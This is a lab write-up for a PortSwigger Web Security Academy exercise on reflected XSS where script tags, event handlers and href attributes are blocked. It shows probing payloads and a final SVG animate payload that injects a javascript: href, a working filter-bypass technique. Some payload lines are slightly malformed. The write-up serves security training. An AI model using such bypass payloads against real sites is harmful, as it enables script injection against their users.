---
title: "XSS with Blocked Events and href Attributes | PortSwigger"
description: >-
  XSS with Blocked Events and href Attributes notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS with Blocked Events and href Attributes

### Reflected XSS with Event Handlers and href Attributes Blocked

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked" %}

Lab d The operation must inject a clickable element with the words **"Click"** (or equivalent) and trigger `alert()` at the click.

Insert a visible element bearing the word **Click** which, when the user clicks on it, executes `alert()` despite the ban on event managers and `href`.

```javascript
<script>
```

* Inserting `<script>` returns: _Tag is not allowed_.

<figure><img src="../../.gitbook/assets/image (404).png" alt=""><figcaption></figcaption></figure>

* The `<a>` tag is accepted (e.g. `<a>test</a>`),

```javascript
<a>test</a>
```

<figure><img src="../../.gitbook/assets/image (405).png" alt="" width="510"><figcaption></figcaption></figure>

The `href` attribute is refused — `href="JavaScript:..."` is blocked.

```javascript
<a href="javascript:alert(0);"Click me</a>
```

<figure><img src="../../.gitbook/assets/image (406).png" alt=""><figcaption></figcaption></figure>

* SVG elements are allowed (`<svg>` is accepted).

```javascript
<svg>
```

<figure><img src="../../.gitbook/assets/image (407).png" alt="" width="563"><figcaption></figcaption></figure>

* SVG animation elements (such as `<animate>`) seem present and exploitable.

<figure><img src="../../.gitbook/assets/image (408).png" alt=""><figcaption></figcaption></figure>

**Tentatives —**

* Inject `<script>` → rejected.
* Use `<a href="JavaScript:...">` → forbidden attribute.
* Contour blocking by combining SVG and animation elements to transfer a `href` value to an anchor and thus try to run `JavaScript:alert(0)` at the click.

```javascript
<svg><a><animate attributeName=href values=javascript:alert(0) /><text x=30 y=30>Click me!</script></a>
```
